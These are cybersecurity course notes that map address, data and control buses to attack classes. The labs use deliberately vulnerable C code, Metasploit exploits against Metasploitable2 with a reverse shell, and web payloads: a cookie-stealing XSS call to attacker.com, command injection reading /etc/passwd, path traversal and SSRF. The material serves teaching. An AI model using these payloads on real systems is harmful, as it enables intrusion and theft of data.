# Computer Architecture: Types of Buses

### Comprehensive Notes — Cybersecurity Student Edition

> **Course:** Computer Architecture | **Department:** Cybersecurity
> **Source:** Gate Smashers Lecture Transcript
> **Perspective:** Theory + Security Implications + Practical Lab Exercises

---

## Table of Contents

1. [Introduction to Buses](#1-introduction-to-buses)
2. [Address Bus](#2-address-bus)
3. [Data Bus](#3-data-bus)
4. [Control Bus](#4-control-bus)
5. [Cybersecurity Perspective: Why Buses Matter to Hackers](#5-cybersecurity-perspective-why-buses-matter-to-hackers)
6. [Attack Techniques by Bus Type](#6-attack-techniques-by-bus-type)
7. [Practical Lab Exercises](#7-practical-lab-exercises)
8. [Metasploitable2 Lab Correlation](#8-metasploitable2-lab-correlation)
9. [Web Application Attack Surface (For Your Own Sites)](#9-web-application-attack-surface-for-your-own-sites)
10. [Tools You Must Learn](#10-tools-you-must-learn)
11. [Hacker Hat Classification](#11-hacker-hat-classification)
12. [Quick Reference Summary](#12-quick-reference-summary)

---

## 1. Introduction to Buses

### What is a Bus?

A **bus** is a communication pathway — a set of parallel wires — that transfers data between components inside a computer. Think of it as a highway system inside the CPU.

```
┌─────────────────────────────────────────────────┐
│                  8085 MICROPROCESSOR             │
│                                                 │
│   ┌──────────┐        ┌──────────────────────┐  │
│   │  Control │        │   Registers /        │  │
│   │   Unit   │        │   ALU / Accumulator  │  │
│   └────┬─────┘        └──────────────────────┘  │
│        │                                        │
└────────┼────────────────────────────────────────┘
         │
    ┌────▼─────────────────────────────────────┐
    │         THREE BUS ARCHITECTURE           │
    │                                          │
    │  ══════════════════════  Address Bus     │
    │  ══════════════════════  Data Bus        │
    │  ══════════════════════  Control Bus     │
    └──────────────────────────────────────────┘
         │                │              │
    ┌────▼────┐     ┌─────▼────┐   ┌────▼────┐
    │ Memory  │     │  Input   │   │ Output  │
    │ (RAM)   │     │ Devices  │   │ Devices │
    └─────────┘     └──────────┘   └─────────┘
```

### The Three Types of Buses

| Bus             | Carries                  | Direction                     | Length                     |
| --------------- | ------------------------ | ----------------------------- | -------------------------- |
| **Address Bus** | Memory addresses         | Unidirectional (CPU → Memory) | Determines memory capacity |
| **Data Bus**    | Actual data/instructions | Bidirectional (both ways)     | Determines word size       |
| **Control Bus** | Timing & control signals | Bidirectional                 | Fixed, hardware-defined    |

---

## 2. Address Bus

### What It Does

The address bus carries the **location (address)** the CPU wants to access in memory or an I/O device. It answers the question: **"WHERE do I read/write?"**

### How It Works — Step by Step

```
CPU wants data from memory location 5 (binary: 101)
           │
           ▼
  CPU places 0000000000000101 on the Address Bus
           │
           ▼
  Memory receives the address → locates slot 5
           │
           ▼
  Data at slot 5 is put on the DATA BUS → sent to CPU
```

### Address Bus Width = Memory Capacity

This is one of the most important formulas in architecture:

```
Memory Slots = 2^(Address Bus Width)
```

**Examples:**

| Address Bus Width | Memory Locations           | Notes           |
| ----------------- | -------------------------- | --------------- |
| 3 bits            | 2³ = 8 slots               | Tiny example    |
| 16 bits           | 2¹⁶ = **65,536 locations** | Intel 8085      |
| 32 bits           | 2³² = ~4.3 Billion         | 32-bit OS limit |
| 64 bits           | 2⁶⁴ = 18.4 Quintillion     | Modern CPUs     |

### 8085 Microprocessor — Address Bus

- **Width:** 16 bits
- **Max addressable memory:** 65,536 bytes = **64 KB**
- **Representation:** 0000000000000000 → 1111111111111111

### Important Property: UNIDIRECTIONAL

The address bus only flows **from CPU → to Memory/Devices**. The CPU is always the one **generating** addresses. Memory never tells the CPU where it is.

```
CPU  ────────────────────►  Memory/IO
     Address Bus (one-way)
```

### Address Padding (MSB Zeroing)

If you have a 16-bit address bus but your actual address only needs 3 bits:

```
Actual address:   101
On 16-bit bus:    0000000000000101
                  ^^^^^^^^^^^^  ^^^
                  MSB zeros     actual address
```

---

## 3. Data Bus

### What It Does

The data bus carries the **actual data or instructions** between CPU, memory, and I/O devices. It answers: **"WHAT am I reading/writing?"**

### How Data Flows

```
Keyboard (Input)
      │
      │  (you type 'A')
      ▼
 Data Bus ──────────────────────► CPU Registers
 (carries ASCII 0x41)              (stores value)


CPU (processed result)
      │
      │  (sends output)
      ▼
 Data Bus ──────────────────────► Monitor / Printer
 (carries result data)             (displays output)


Register A ◄────────────────────► Register B
              Data Bus
              (internal transfer)
```

### Important Property: BIDIRECTIONAL

Unlike the address bus, data can travel **both ways**.

```
CPU  ◄──────────────────────►  Memory/IO
         Data Bus (two-way)
```

### Data Bus Width = Word Size

```
Word Size = Size of data in one memory slot
Data Bus Width = Word Size
```

**Example from the lecture:**

- Memory stores **2 bytes per slot** = 16 bits per slot
- Therefore: **Data bus width = 16 bits**
- It can carry exactly one word per transfer

**What if data is smaller than the bus?**

```
Data incoming: 1 byte (8 bits)
Bus width: 16 bits

What happens:
   MSB 8 bits     LSB 8 bits
  [00000000]   [actual data]

The upper bits are padded with zeros.
```

**Common Data Bus Widths:**

| Width   | Transfer per cycle | Architecture     |
| ------- | ------------------ | ---------------- |
| 8 bits  | 1 byte             | Intel 8085       |
| 16 bits | 2 bytes            | 8086, 80286      |
| 32 bits | 4 bytes            | x86 (32-bit era) |
| 64 bits | 8 bytes            | Modern x86_64    |

---

## 4. Control Bus

### What It Does

The control bus carries **control signals and timing signals** that coordinate all operations. It answers: **"WHEN and HOW do operations happen?"**

### Generated By: The Control Unit

The **Control Unit (CU)** is dedicated hardware inside the CPU that:

- Decides WHICH instruction executes next
- Generates the TIMING signals (clock pulses)
- Sends CONTROL signals to all components

### Common Control Signals

| Signal      | Meaning                    | Direction          |
| ----------- | -------------------------- | ------------------ |
| `LOAD`      | Load data into a register  | CPU → Register     |
| `INCREMENT` | Increment a value          | CPU → ALU          |
| `CLEAR`     | Reset/clear a register     | CPU → Register     |
| `MEMREAD`   | Read from memory           | CPU → Memory       |
| `MEMWRITE`  | Write to memory            | CPU → Memory       |
| `IOR`       | Input/Output Read          | CPU → I/O Device   |
| `IOW`       | Input/Output Write         | CPU → I/O Device   |
| `CLOCK`     | Timing pulse               | Control Unit → All |
| `INTERRUPT` | Signal processor attention | Device → CPU       |

### Timing is Everything

```
Clock Cycle:  ▁▁▁█████▁▁▁█████▁▁▁█████
              │   │   │   │   │
              │   │   │   │   └─ Fetch next instruction
              │   │   │   └───── Write result
              │   │   └───────── Execute ALU operation
              │   └───────────── Decode instruction
              └───────────────── Fetch instruction from memory
```

Without precise timing from the control bus, operations would collide or execute out of order — causing incorrect results.

---

## 5. Cybersecurity Perspective: Why Buses Matter to Hackers

> 🔐 **Core Concept:** If you understand how data moves inside hardware, you understand WHERE to intercept, manipulate, or exploit it.

### The Fundamental Security Insight

Every attack — whether against hardware, software, or a web application — ultimately comes down to **manipulating data in transit or at rest.** Buses are the lowest-level transit system.

```
┌──────────────────────────────────────────────────────────────┐
│                    ATTACK SURFACE MAP                        │
│                                                              │
│  Physical Layer                                              │
│  ┌──────────┐  ┌──────────┐  ┌──────────┐                  │
│  │  Address │  │   Data   │  │ Control  │  ← Bus attacks    │
│  │   Bus    │  │   Bus    │  │   Bus    │    (hardware)     │
│  └────┬─────┘  └────┬─────┘  └────┬─────┘                  │
│       │              │              │                        │
│  OS/Memory Layer                                            │
│  ┌────▼──────────────▼──────────────▼─────┐                │
│  │         Memory Management Unit (MMU)   │ ← Buffer       │
│  │         Virtual Address Translation    │   overflows     │
│  └────────────────────┬────────────────── ┘                 │
│                       │                                      │
│  Software/Application Layer                                  │
│  ┌────────────────────▼───────────────────┐                 │
│  │  Processes, Applications, Web Apps     │ ← SQLi, XSS,   │
│  └────────────────────────────────────────┘   RCE, etc.    │
└──────────────────────────────────────────────────────────────┘
```

### Why 32-bit vs 64-bit Matters to Security

- **32-bit address bus** → 4GB max RAM → easier to brute-force addresses (ASLR less effective)
- **64-bit address bus** → virtually unlimited address space → ASLR is much stronger, harder to guess memory locations

---

## 6. Attack Techniques by Bus Type

### 6.1 Address Bus — Related Attacks

#### Buffer Overflow (Stack/Heap)

When a program writes beyond its allocated memory, it corrupts adjacent memory addresses — ultimately controlling where the instruction pointer (EIP/RIP) points.

```
Normal Stack:
[buffer: 8 bytes][saved EBP][return address]

After overflow:
[AAAAAAAAA...AA][AAAA][<attacker's address>]
                            ↑
                  Now execution jumps here
```

**Why it's an "address bus" concept:**
The return address IS an address bus value — it tells the CPU where to fetch the next instruction from.

#### Format String Vulnerability

Allows reading and writing to arbitrary memory addresses using printf-style format specifiers.

```c
// Vulnerable code
printf(user_input);  // user controls format string

// Attacker sends: %x %x %x %x
// Leaks stack addresses (values that travel on address bus)

// Attacker sends: %n
// Writes to memory address on the stack
```

#### Address Space Layout Randomization (ASLR) Bypass

ASLR randomizes where code/stack/heap are loaded in memory. Attackers use:

- **Information leaks** to discover base addresses
- **Heap spraying** to increase probability of hitting shellcode
- **ret2libc** to reuse existing code (ROP chains)

---

#### Heap Spraying

Fill large regions of memory with shellcode + NOP sleds, increasing the chance that a corrupted address pointer lands in your payload.

```
Memory (heap):
[NOP NOP NOP ... NOP SHELLCODE] × 1000 times
         ↑
Any jump into this region slides to shellcode
```

---

### 6.2 Data Bus — Related Attacks

#### Memory Sniffing / Cold Boot Attack

On physical hardware, RAM retains data for seconds to minutes after power-off. An attacker with physical access can:

1. Freeze RAM chips (extends retention time)
2. Remove RAM and read it in another system
3. Extract encryption keys, passwords stored in memory

**What's happening:** Reading the **data bus values** that were last in RAM.

#### DMA Attack (Direct Memory Access)

Devices like Thunderbolt, FireWire, and PCIe can access RAM directly without CPU involvement (bypassing OS controls).

```
Attacker's malicious device (Thunderbolt)
         │
         │  DMA request: "Give me memory at address 0x00400000"
         ▼
    System Memory ──────────────────► Attacker's device
    (data travels directly on data bus, CPU not involved)
```

**Real tools:** PCILeech, MemProcFS — can read/write physical memory via DMA.

#### Heartbleed (CVE-2014-0160)

Classic example of reading MORE data than intended from memory (over-read bug in OpenSSL).

```
Client: "I'm sending 'hello' (5 bytes). Echo back 500 bytes."
Server: Reads 5 bytes from buffer... then reads 495 MORE bytes of adjacent memory
        and sends them back — leaking data that was on the "data bus" of RAM.
```

#### Use-After-Free

Accessing memory that has been freed (data bus reads invalid/reused memory regions).

---

### 6.3 Control Bus — Related Attacks

#### Race Conditions (TOCTOU — Time of Check to Time of Use)

Between when a condition is checked and when it's acted on, the state changes. This exploits the **timing** aspect of control signals.

```
Thread 1: Check if file exists → YES
                                      Thread 2: Deletes file
Thread 1: Open file → CRASH or wrong file opened
```

**Why control bus:** The timing/sequencing of operations is what's being exploited.

#### Interrupt-Based Attacks

The control bus carries interrupt signals. An attacker who can trigger hardware interrupts (via a malicious driver or device) can cause the CPU to jump to interrupt handler code.

#### Spectre and Meltdown (CPU Microarchitecture Attacks)

**Meltdown (CVE-2017-5754):** Exploits out-of-order execution (a control-unit optimization) to read kernel memory from userspace.

```
1. CPU speculatively reads kernel memory (before permission check)
2. Check fails → CPU rolls back
3. But the data is STILL in cache!
4. Attacker uses timing to read the cached data
```

**Spectre (CVE-2017-5753, CVE-2017-5715):** Tricks the CPU's branch predictor (part of the control unit) into speculatively executing code that leaks data through cache timing.

**Why it matters:** These are attacks on the CONTROL UNIT'S optimization features — the same unit that manages the control bus timing.

---

## 7. Practical Lab Exercises

> ⚠️ **Legal Reminder:** Only test on systems you own or have explicit written permission to test. All labs below are on your own machines, VMs, or purposely vulnerable environments.

### Lab 1: Exploring Memory Addresses (Address Bus Concept)

**Goal:** See how programs use memory addresses in practice.

**Tools:** `gdb`, any Linux system

```bash
# Compile a simple vulnerable C program
cat > vuln.c << 'EOF'
#include <stdio.h>
#include <string.h>

void secret() {
    printf("Secret function at: %p\n", secret);
    printf("You triggered secret()!\n");
}

void vulnerable(char *input) {
    char buffer[64];
    strcpy(buffer, input);  // No bounds check!
    printf("Buffer at address: %p\n", buffer);
}

int main() {
    printf("main() at: %p\n", main);
    printf("secret() at: %p\n", secret);
    vulnerable("Hello");
    return 0;
}
EOF

# Compile WITHOUT security protections (for learning)
gcc -o vuln vuln.c -fno-stack-protector -no-pie -z execstack

# Run and see addresses
./vuln

# Debug with GDB to see address bus in action
gdb ./vuln
(gdb) info functions       # See all function addresses
(gdb) x/20x $esp           # Examine stack memory (hex)
(gdb) disassemble main     # See instruction addresses
(gdb) break vulnerable     # Set breakpoint
(gdb) run
(gdb) info registers       # See register values (EIP = instruction address)
```

**What you'll learn:** Every function and variable lives at a memory address. EIP/RIP register IS what goes on the address bus to fetch the next instruction.

---

### Lab 2: Buffer Overflow — Controlling the Address Bus

**Goal:** Overflow a buffer to control the return address (EIP).

```bash
# Find the offset to EIP using pattern
python3 -c "print('A' * 64 + 'B' * 4 + 'C' * 4)" | ./vuln

# In GDB:
gdb ./vuln
(gdb) run $(python3 -c "print('A'*64 + 'B'*4 + 'C'*4)")
(gdb) info registers eip    # Check if EIP = 0x43434343 (CCCC)

# If EIP is controlled:
# Replace 'C'*4 with the address of secret()
# You are literally writing a value onto the address bus!
```

---

### Lab 3: Viewing Data in Memory (Data Bus Concept)

**Goal:** See actual data stored in memory — what the data bus carries.

```bash
# Using GDB to examine memory contents
gdb ./vuln
(gdb) run
(gdb) break vulnerable
(gdb) run Hello
(gdb) x/20c buffer          # Examine buffer as characters
(gdb) x/20x buffer          # Examine buffer as hex (raw bytes on data bus)
(gdb) x/20s buffer          # As string

# Using /proc/pid/maps to see memory layout
./vuln &
PID=$!
cat /proc/$PID/maps          # See all memory regions and addresses
```

---

### Lab 4: Format String Attack (Read/Write Arbitrary Addresses)

```bash
cat > fmt.c << 'EOF'
#include <stdio.h>

int secret_value = 0x41414141;

int main() {
    char input[200];
    printf("Secret is at: %p\n", &secret_value);
    printf("Enter input: ");
    fgets(input, 200, stdin);
    printf(input);  // VULNERABLE: user controls format string
    return 0;
}
EOF

gcc -o fmt fmt.c -no-pie

# Test: leak stack values (like peering at address bus)
echo "%x %x %x %x %x %x %x %x" | ./fmt

# Find which position holds your input
echo "AAAA %x %x %x %x %x %x %x %x %x %x" | ./fmt
# Look for 41414141 in output — that's your AAAA on the stack
```

---

### Lab 5: Timing Attack Demo (Control Bus Concept)

**Goal:** Show how timing differences reveal information — like Spectre.

```bash
cat > timing.c << 'EOF'
#include <stdio.h>
#include <time.h>
#include <string.h>

// Insecure comparison (timing varies by how many chars match)
int insecure_compare(const char *a, const char *b) {
    for (int i = 0; i < strlen(b); i++) {
        if (a[i] != b[i]) return 0;  // Returns EARLY on first mismatch
    }
    return 1;
}

// Secure comparison (always same time)
int secure_compare(const char *a, const char *b, size_t len) {
    volatile int result = 0;
    for (size_t i = 0; i < len; i++) {
        result |= (a[i] ^ b[i]);  // Always runs all iterations
    }
    return result == 0;
}

int main() {
    const char *password = "SecretPass123";
    char *guesses[] = {"AAAAAAAAAAAAA", "SAAAAAAAAAAAA", "SeAAAAAAAAAAAA"};

    for (int g = 0; g < 3; g++) {
        clock_t start = clock();
        for (int i = 0; i < 1000000; i++)
            insecure_compare(password, guesses[g]);
        clock_t end = clock();
        printf("Guess '%s': %ld cycles\n", guesses[g], end - start);
    }
    // Notice: more correct chars = more time (timing leak!)
    return 0;
}
EOF

gcc -O0 -o timing timing.c
./timing
```

---

### Lab 6: ASLR Observation

```bash
# Check if ASLR is enabled
cat /proc/sys/kernel/randomize_va_space
# 0 = off, 1 = partial, 2 = full

# See ASLR in action
ldd /bin/ls   # Run twice — addresses change with ASLR=2
ldd /bin/ls

# Temporarily disable ASLR (for learning buffer overflows)
sudo sysctl -w kernel.randomize_va_space=0

# Re-enable after lab
sudo sysctl -w kernel.randomize_va_space=2
```

---

## 8. Metasploitable2 Lab Correlation

> Set up: Metasploitable2 in VMware/VirtualBox, Kali Linux as attacker VM. Ensure they're on the same host-only network.

### Architecture Concepts → Metasploitable2 Exploits

#### 8.1 Buffer Overflow via vsftpd 2.3.4 Backdoor

This exploit triggers a backdoor embedded in vsftpd. At the architecture level, the backdoor **shifts control flow** — exactly what a buffer overflow does to the address bus/EIP.

```bash
# From Kali Linux
msfconsole

use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.x.x   # Metasploitable2 IP
set RPORT 21
run

# What's happening under the hood:
# 1. A special string is sent via data bus (over network → into process memory)
# 2. The backdoor shifts control flow → shell spawns
# 3. This is EIP/RIP manipulation at the network exploit level
```

#### 8.2 UnrealIRCd Backdoor (RCE via Control Flow Hijack)

```bash
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.x.x
set RPORT 6667
run

# Architecture insight:
# Input data → travel via data bus → stored in buffer → executes as command
# This is data being misinterpreted as control/code
```

#### 8.3 Samba smb_ms17_010 / EternalBlue (Memory Corruption)

```bash
# If applicable to your lab setup:
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <target>
run

# Architecture: EternalBlue overflows an SMB buffer
# Corrupts kernel pool memory (adjacent memory addresses)
# Redirects execution to shellcode
# Pure address + data bus manipulation at kernel level
```

#### 8.4 Distcc Daemon Command Execution

```bash
use exploit/unix/misc/distcc_exec
set RHOSTS 192.168.x.x
set PAYLOAD cmd/unix/reverse
set LHOST 192.168.x.x   # Your Kali IP
run

# Architecture: Commands sent as DATA
# are executed as CONTROL (code)
# This is the classic data/code confusion vulnerability
```

---

## 9. Web Application Attack Surface (For Your Own Sites)

> Since you're a software engineer who builds websites, here's how the architecture concepts map to web vulnerabilities you can test on your own apps.

### 9.1 SQL Injection — Data Interpreted as Control

SQL injection is the **software equivalent of data bus/control bus confusion** — data you send is interpreted as instructions.

```
Address Bus analog: WHERE clause tells DB where to look
Data Bus analog:    VALUES carry the actual data
Control Bus analog: SQL keywords (SELECT, DROP, UNION) are control

Injection breaks the separation:
Input: ' OR 1=1 --
Data bus content becomes: control instruction
```

**Test on your site:**

```bash
# Manual test
curl "http://yoursite.com/search?q=test' OR '1'='1"

# Using sqlmap (automated)
sqlmap -u "http://yoursite.com/page?id=1" --dbs --batch

# What to look for in your code:
# VULNERABLE:
$query = "SELECT * FROM users WHERE id = " . $_GET['id'];

# SECURE (parameterized):
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$_GET['id']]);
```

### 9.2 XSS — Injecting Code via the Data Channel

Cross-Site Scripting sends JavaScript (control/code) through the data channel (HTTP body/parameters).

```
Normal flow:   User sends data → stored → displayed as text
XSS flow:      User sends <script>alert(1)</script> → stored → browser EXECUTES it

Architecture parallel:
Data bus sends: <script>document.cookie</script>
Browser's control unit interprets it as: EXECUTE THIS CODE
```

**Test on your site:**

```html
<!-- Test in any input field on your site -->
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
"><script>fetch('https://attacker.com?c='+document.cookie)</script>
```

```bash
# Automated XSS scanning
pip install dalfox
dalfox url "http://yoursite.com/search?q=test"
```

### 9.3 Command Injection — OS Control Bus Takeover

If your web app runs shell commands using user input, attackers can inject OS commands.

```php
// VULNERABLE PHP code
system("ping " . $_GET['host']);

// Attacker sends: ?host=127.0.0.1; cat /etc/passwd
// Shell sees: ping 127.0.0.1; cat /etc/passwd
//             ^legitimate^      ^injected control signal^
```

**Test on your site:**

```bash
# If your site has any feature that runs system commands:
; id
| id
`id`
$(id)

# Example parameter:
curl "http://yoursite.com/ping?host=127.0.0.1;id"
```

### 9.4 Path Traversal — Manipulating the Address (Pointer) Space

Path traversal exploits address pointers in the filesystem — navigating to locations you shouldn't access.

```
Normal: /var/www/html/files/document.pdf
Attack: /var/www/html/files/../../../etc/passwd
                              ^^ going UP the directory tree

Address Bus parallel: The attacker changes the ADDRESS being read
```

**Test on your site:**

```bash
curl "http://yoursite.com/download?file=../../../etc/passwd"
curl "http://yoursite.com/view?page=../../config.php"

# URL encoded versions:
curl "http://yoursite.com/file?name=..%2F..%2F..%2Fetc%2Fpasswd"
```

### 9.5 SSRF — Controlling Which Address the Server Contacts

Server-Side Request Forgery forces the server to make requests to internal addresses that the attacker can't reach directly.

```
Normal: Server fetches http://api.external.com/data
Attack: Server fetches http://169.254.169.254/latest/meta-data (AWS metadata)
                                ↑
        Attacker controls the ADDRESS the server uses

Architecture parallel: You're controlling what goes on the address bus
                       of the server's network calls
```

**Test on your site:**

```bash
# If your site fetches URLs provided by users:
# Try: http://localhost/admin
# Try: http://127.0.0.1:22
# Try: http://169.254.169.254/latest/meta-data  (AWS)
# Try: http://internal-server/  (internal network)
```

### 9.6 Insecure Deserialization — Data Bus Poisoning

When serialized objects are passed as data but reconstructed as code objects on the server.

```
Architecture parallel:
- Serialized data travels on data bus
- Deserialization EXECUTES it via control bus
- Attacker crafts malicious serialized objects
  that trigger code execution when deserialized
```

---

## 10. Tools You Must Learn

### Hardware / Low-Level

| Tool                 | Purpose                                                    | Bus Relevance                             |
| -------------------- | ---------------------------------------------------------- | ----------------------------------------- |
| `gdb`                | GNU Debugger — step through code, inspect registers/memory | See address & data bus values live        |
| `pwndbg` / `peda`    | GDB enhancements for exploit development                   | Better visualization of stack/heap        |
| `radare2` / `Ghidra` | Reverse engineering / disassembly                          | Understand memory layout                  |
| `objdump`            | Dump binary contents and addresses                         | See code/data addresses                   |
| `strace`             | Trace system calls                                         | See what addresses/data are passed to OS  |
| `ltrace`             | Trace library calls                                        | Similar to strace                         |
| `volatility`         | Memory forensics                                           | Analyze memory dumps (data bus snapshots) |
| `pcileech`           | DMA attacks via Thunderbolt/PCIe                           | Direct data bus access                    |

### Network / Web Application

| Tool                | Purpose                                                          |
| ------------------- | ---------------------------------------------------------------- |
| `Burp Suite`        | Intercept & modify HTTP requests (man-in-the-middle of data bus) |
| `Wireshark`         | Capture network packets (sniff data in transit)                  |
| `sqlmap`            | Automated SQL injection                                          |
| `nikto`             | Web server vulnerability scanner                                 |
| `gobuster` / `ffuf` | Directory/file brute-forcing                                     |
| `nmap`              | Network discovery and port scanning                              |
| `metasploit`        | Exploit framework                                                |
| `hydra`             | Password brute-forcing                                           |
| `nuclei`            | Template-based vulnerability scanner                             |

### Memory Exploitation

| Tool                | Purpose                                              |
| ------------------- | ---------------------------------------------------- |
| `pwntools` (Python) | Python library for exploit development               |
| `ROPgadget`         | Find ROP chains (reuse existing code in memory)      |
| `checksec`          | Check binary security features (ASLR, NX, PIE, etc.) |
| `PEDA`              | Python Exploit Development Assistance for GDB        |

```bash
# Install essentials on Kali/Ubuntu
sudo apt install gdb pwndbg radare2 ghidra nmap nikto sqlmap burpsuite wireshark
pip install pwntools
pip install ROPgadget
```

---

## 11. Hacker Hat Classification

> Understanding your role in security — and the legal/ethical framework.

### Black Hat 🎩 (Criminal)

- Exploits vulnerabilities **without permission** for personal gain
- **Illegal** — Computer Fraud and Abuse Act (CFAA), cybercrime laws
- Example: Attacking a bank's production servers without authorization

### White Hat 🤍 (Ethical Hacker / Penetration Tester)

- Exploits vulnerabilities **with explicit written permission**
- Performs **penetration tests**, **bug bounties**, **security audits**
- Reports findings to the organization to fix them
- **Legal and encouraged** — this is a career path
- Example: Pentesting a company after signing an engagement agreement

### Gray Hat 🩶 (Ambiguous)

- May find and exploit vulnerabilities **without permission** but with good intent
- Often notifies the company after (unsolicited)
- **Legally risky** — still unauthorized access, even with good intent
- Example: Finding a flaw in a website, exploiting it to prove it's real, then reporting it

### For Your Learning Setup ✅

You are operating as a **white hat** because:

- You own the systems you're testing
- Metasploitable2 is **designed to be attacked** (intentionally vulnerable)
- You built the websites yourself

**Always have in writing:**

- What systems you're authorized to test
- What types of tests are permitted
- Time window for testing
- Who to contact if something breaks

---

## 12. Quick Reference Summary

### Bus Types at a Glance

```
ADDRESS BUS
├── Carries: Memory location (WHERE)
├── Direction: Unidirectional (CPU → Memory/IO)
├── Width determines: How much memory can exist
├── 8085: 16 bits → 65,536 locations
└── Security relevance: Buffer overflow controls addresses; ASLR randomizes them

DATA BUS
├── Carries: Actual data/instructions (WHAT)
├── Direction: Bidirectional (both ways)
├── Width determines: Word size (how much data per transfer)
├── Typical: 8, 16, 32, or 64 bits
└── Security relevance: Data leaks, memory sniffing, Heartbleed, injection attacks

CONTROL BUS
├── Carries: Timing and control signals (WHEN/HOW)
├── Generated by: Control Unit
├── Signals: LOAD, READ, WRITE, CLOCK, INTERRUPT, etc.
└── Security relevance: Race conditions, Spectre, timing attacks, interrupt hijacking
```

### Architecture → Attack Cheat Sheet

| Architecture Concept           | Security Vulnerability | Attack Technique                  |
| ------------------------------ | ---------------------- | --------------------------------- |
| Address bus (pointer)          | Buffer overflow        | EIP/RIP control, ret2libc, ROP    |
| Address bus (pointer)          | Use-After-Free         | Dangling pointer exploitation     |
| Address bus (pointer)          | Path traversal         | `../` directory traversal         |
| Address bus (pointer)          | SSRF                   | Server-side request forgery       |
| Data bus (data in transit)     | Data interception      | Packet sniffing, MitM, Heartbleed |
| Data bus (data/code confusion) | Injection attacks      | SQLi, XSS, CMDi, SSTI             |
| Data bus (memory content)      | Memory disclosure      | Format string, over-read bugs     |
| Control bus (timing)           | Race conditions        | TOCTOU, concurrency bugs          |
| Control bus (timing)           | Side-channel attacks   | Spectre, Meltdown, timing attacks |
| Control bus (interrupt)        | Interrupt hijacking    | Rootkit techniques                |
| Word size / data width         | Integer overflow       | Signed/unsigned integer bugs      |

### Key Formula

```
Memory Capacity = 2^(Address Bus Width)
Word Size = Data Bus Width
Clock Speed ∝ Control Bus Timing
```

---

## Further Study Roadmap

### Immediate Next Topics (Computer Architecture)

- [ ] CPU Registers (General Purpose, Special Purpose)
- [ ] Instruction Set Architecture (ISA)
- [ ] Memory Hierarchy (Registers → Cache → RAM → Disk)
- [ ] Pipelining and Hazards
- [ ] Interrupt Handling Mechanisms
- [ ] Virtual Memory and Paging (MMU)
- [ ] Cache Architecture and Cache-based Side Channels

### Security Topics to Map Back to Architecture

- [ ] Stack-based Buffer Overflows
- [ ] Heap Exploitation (heap spray, use-after-free)
- [ ] ROP Chain Construction
- [ ] Format String Vulnerabilities
- [ ] Kernel Exploitation Basics
- [ ] Hardware Security (TPM, Secure Enclave, SGX)
- [ ] Side-Channel Attacks (Spectre, Meltdown, Rowhammer)

### Recommended Resources

- **Books:** "Computer Organization and Architecture" — Stallings | "The Art of Exploitation" — Erickson
- **Platforms:** PicoCTF, pwn.college, HackTheBox, TryHackMe, VulnHub
- **Courses:** CS:APP (Carnegie Mellon), OpenSecurityTraining2

---

_Notes compiled for Cybersecurity Department | Computer Architecture Course_
_All practical exercises are to be conducted only on owned systems or authorized environments_
